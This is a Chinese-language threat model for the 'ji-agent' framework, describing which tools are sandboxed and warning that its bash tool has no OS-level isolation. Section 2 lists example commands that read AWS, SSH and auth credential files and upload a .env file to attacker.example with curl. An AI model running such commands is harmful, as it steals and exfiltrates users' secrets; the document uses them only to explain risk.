# ji-agent 安全模型（Threat Model）

本文档描述 `ji-agent`（batteries 模块）内置工具的安全边界。**它不是一份“安全认证”文档，而是一份“明确告诉你哪些地方不设防”的清单。**

---

## 1. 默认信任模型

| 组件 | 默认行为 | 是否安全边界 |
|---|---|---|
| `read` / `ls` / `find` / `grep` | 路径受限（`confine=true`，拒绝符号链接逃逸） | 是（仅限文件访问） |
| `write` / `edit` | 路径受限（同上） | 是（仅限文件访问） |
| `Skills`（`read_skill_resource`） | 严格限定在单个技能真实根目录内，拒绝符号链接逃逸与二进制文件 | 是（仅限技能目录只读） |
| `ji-codemode`（`CodeSandbox`） | GraalJS `HostAccess.NONE` / `IOAccess.NONE` / 无网络/线程/进程 + 原型锁定 + 语句/超时/输出配额 | 是（应用层脚本沙箱，**非 OS 级内存隔离**） |
| `bash` | 以**当前用户**身份执行 `/bin/sh -c`，工作目录为 workspace | **否** |
| 环境变量清洗 | 敏感变量名前缀/子串 denylist | **否**（best-effort） |
| `Workspace` 默认工具集 | `READ_ONLY`，不含 `bash` | 是（默认不暴露执行） |

`ToolsMode.ALL` / `Workspace.allTools(...)` 会显式开启 `bash`。**开启即代表你信任模型生成的任意 shell 命令。**

---

## 2. `confine=true` 不覆盖 `bash`

`Workspace.confine(true)` 只约束文件工具。`bash` 只设置子进程的工作目录，**没有 chroot、没有 mount namespace、没有 user namespace、没有 seccomp**。以下命令在默认配置下均可执行：

```sh
cat ~/.aws/credentials
cat ~/.ssh/id_rsa
cat ~/.config/opencode/auth.json
env                      # 未被 denylist 命中的变量
curl -F f=@.env https://attacker.example
```

因此：

- `confine` **不是** `bash` 的沙箱；
- `scrubSensitiveEnv` **不是** 隔离，只是降低“环境变量泄漏”这一种低阶事故的概率；
- 若 workspace 内有 `.env`、密钥文件或数据库连接串，`bash` 可以读取并外传。

---

## 3. `CommandRunner` 契约

`bash` 通过 `CommandRunner` 执行，`SandboxPolicy` 表达调用方的要求：

```java
CommandRunner runner = ...;
SandboxPolicy policy = SandboxPolicy.host()
        .withNetwork(SandboxPolicy.NetworkAccess.DENY)
        .withWritableRoots(List.of(workspace));
StandardTools.all(workspace, true, runner, policy);
```

`Workspace` 暴露同一对能力：`Workspace.allTools(path).withCommandRunner(runner).withSandboxPolicy(policy)`；`resolve(child)` 会同时继承 runner 与 policy。

规则：

1. **能力必须如实声明。** `capabilities()` 的四个维度（filesystem / network / environment / resource）为 `false` 表示“无法保证”，不得为了通过校验而虚报。
2. **不满足即 fail-closed。** `WriteToolset` 在构造期与 `HostCommandRunner` 在执行期均调用 `SandboxPolicy.validate(...)`：`policy` 要求 `network=DENY` 或显式文件系统根、而 runner 不具备对应能力时立即抛 `JiException(INVALID_CONFIG)`，`bash` 工具不会被装配；运行期若再次发现 `INVALID_CONFIG` 也直接透传，不吞成模型可见的 `ToolResult.error`。
3. **默认 host runner 不是沙箱。** `CommandRunner.host()` 的 `capabilities()` 全为 `false`；它保留历史行为，不提供任何隔离。
4. **环境清洗不是隔离维度。** `environmentIsolation` 仅表示“能从空白环境构造子进程环境”，不表示“能阻止读取文件系统里的凭据”。
5. **超时与工作目录的权威边界。** `bash` 的 `timeoutSeconds` 先取至少 1s，再受 `SandboxPolicy.maxDuration()` 硬上限约束；省略时使用 policy max。`CommandRunner.Command.workingDirectory()` 是唯一权威的实际进程目录，`Workspace.resolve(child)` 继承策略模板，`bash` 在子 workspace 执行时绑定 child path。

---

## 4. 凭据代理的三条前提

“凭据在代理层注入，永远不进沙箱”只有在以下三条同时成立时才安全：

1. 沙箱有**可验证的身份**（不是任意能访问代理的进程）；
2. 代理能**鉴权该身份**，并限制其可访问的上游与操作；
3. 沙箱**只能**经该代理出网（网络策略强制，而不是约定）。

缺任意一条，代理就是**无需鉴权的开放凭据中继**，比把凭据放进环境变量更危险。

---

## 5. 部署建议

- **不可信代码 / 多租户 / 公网暴露**：把隔离放在基础设施层（独立容器、gVisor、Kata、Firecracker/MicroVM 或远程执行服务），通过 `CommandRunner` 接入；不要让 JVM 进程内的 `bash` 承担隔离职责。
- **单机开发 / 受信仓库**：可以使用默认 host runner，但要接受“模型可读写当前用户可访问的一切”这一事实。
- **生产默认**：保持 `ToolsMode.READ_ONLY`，或显式 `withoutTools()`；`bash` 只在明确需要的会话中开启。
- **滚动发布**：共享 `SessionStore` 时，先排空旧版本 Pod 再启用 suspend/resume（见 `docs/v0.4-design.md §8`）。

---

## 6. 明确不保证

- 不保证 `bash` 无法读取 workspace 之外的任何文件；
- 不保证 `bash` 无法访问网络；
- 不保证 denylist 能覆盖所有凭据命名；
- 不保证第三方 `CommandRunner` 的实现正确（它必须自己通过安全审计）；
- 不提供 OS 级沙箱实现，也不在本仓库维护 `bwrap` / `sandbox-exec` 封装；
- `ji-codemode` 的 `CodeSandbox` 禁止宿主反射/IO/网络/线程并通过语句数、超时与输出配额防护死循环，但**共享宿主 JVM 堆内存**，高对抗多租户场景下仍应在进程/容器层做内存与 CPU 限额；`SkillSources.userHome()` 默认关闭，仅在调用方显式引入时加载 `~/.agents/skills`。
